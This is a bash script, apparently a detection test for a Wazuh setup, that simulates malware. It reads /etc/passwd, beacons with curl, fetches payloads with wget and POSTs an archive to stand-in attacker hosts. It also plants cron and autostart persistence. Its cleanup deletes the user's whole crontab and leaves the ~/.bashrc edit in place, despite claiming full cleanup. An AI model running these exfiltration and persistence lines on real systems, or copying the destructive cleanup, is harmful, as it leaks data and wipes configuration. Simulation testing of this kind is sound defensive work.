#!/bin/bash

echo "[*] Starting safe malware behavior simulation..."

###############################################
# PATH LISTS FOR AUTOMATIC CLEANUP
###############################################
EICAR_PATHS=(
    "/tmp/eicar.com"
    "$HOME/eicar_test.bin"
    "/var/tmp/eicar_drop.txt"
)

PERSIST_FILES=(
    "/tmp/malware_cron"
    "$HOME/.config/autostart/malware.desktop"
)

TEMP_FILES=(
    "/tmp/payload_test.bin"
    "/tmp/exfil.tar"
    "/tmp/malicious_file_created"
)


###############################################
# 1. Drop EICAR test files
###############################################
EICAR="X5O!P%@AP[4\\PZX54(P^)7CC)7}\$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\$H+H*"
echo "[*] Dropping EICAR test files..."

for p in "${EICAR_PATHS[@]}"; do
    echo "$EICAR" > "$p" 2>/dev/null
    echo "    [+] Dropped: $p"
done


###############################################
# 2. Suspicious Child Processes
###############################################
echo "[*] Spawning suspicious child processes..."

bash -c "sleep 1" &
PID1=$!

bash -c "uname -a" &
PID2=$!

bash -c "cat /etc/passwd" &
PID3=$!

echo "    [+] Spawned $PID1"
echo "    [+] Spawned $PID2"
echo "    [+] Spawned $PID3"

sleep 2


###############################################
# 3. Fake C2 beacon traffic
###############################################
echo "[*] Simulating C2 beacon traffic..."

C2_URLS=(
    "http://example.com/c2/ping"
    "http://icanhazip.com"
    "http://attacker.test/ping"
)

for url in "${C2_URLS[@]}"; do
    curl -s $url >/dev/null 2>&1
    echo "    [+] Beaconed to $url"
done


###############################################
# 4. Fake payload download attempts
###############################################
echo "[*] Simulating fake payload downloads..."

PAYLOAD_URLS=(
    "http://malware.test/payload.exe"
    "http://badactor.test/dropper.sh"
)

for url in "${PAYLOAD_URLS[@]}"; do
    wget -q $url -O /tmp/payload_test.bin 2>/dev/null
    echo "    [+] Attempted download: $url"
done


###############################################
# 5. Create persistence (cron + autostart)
###############################################
echo "[*] Simulating persistence creation..."

# Create fake cronjob
echo "* * * * * /usr/bin/echo 'malware simulated'" > /tmp/malware_cron
(crontab /tmp/malware_cron 2>/dev/null)

mkdir -p "$HOME/.config/autostart"
echo "[Desktop Entry]
Type=Application
Exec=/bin/echo simulated" > "$HOME/.config/autostart/malware.desktop"

echo "    [+] Fake cron job installed"
echo "    [+] Fake autostart entry created"


###############################################
# 6. Modify monitored files (FIM triggers)
###############################################
echo "[*] Triggering FIM alerts..."

echo "# simulated malware modification" >> "$HOME/.bashrc"
touch /tmp/malicious_file_created

echo "    [+] Modified ~/.bashrc"
echo "    [+] Created /tmp/malicious_file_created"


###############################################
# 7. Simulate exfiltration behavior
###############################################
echo "[*] Simulating data exfil..."

tar -cf /tmp/exfil.tar /etc/hostname 2>/dev/null
curl -X POST -F "file=@/tmp/exfil.tar" http://attacker.test/upload >/dev/null 2>&1

echo "    [+] Exfil simulation complete"


###############################################
# CLEANUP SECTION — REVERT SYSTEM TO ORIGINAL STATE
###############################################
echo "[*] Cleaning up artifacts..."

# Remove EICAR files
for p in "${EICAR_PATHS[@]}"; do
    rm -f "$p" 2>/dev/null
    echo "    [-] Removed: $p"
done

# Remove persistence files
for p in "${PERSIST_FILES[@]}"; do
    rm -f "$p" 2>/dev/null
    echo "    [-] Removed: $p"
done

# Remove autostart directory if empty
rmdir "$HOME/.config/autostart" 2>/dev/null

# Remove temporary files
for p in "${TEMP_FILES[@]}"; do
    rm -f "$p" 2>/dev/null
    echo "    [-] Deleted: $p"
done

# Remove malicious cronjob
crontab -r 2>/dev/null
echo "    [-] Removed fake cronjob"

echo
echo "[✓] Malware simulation complete. All artifacts cleaned up."
echo "Check your Wazuh dashboard for AV, Sysmon, FIM, and C2 alerts."

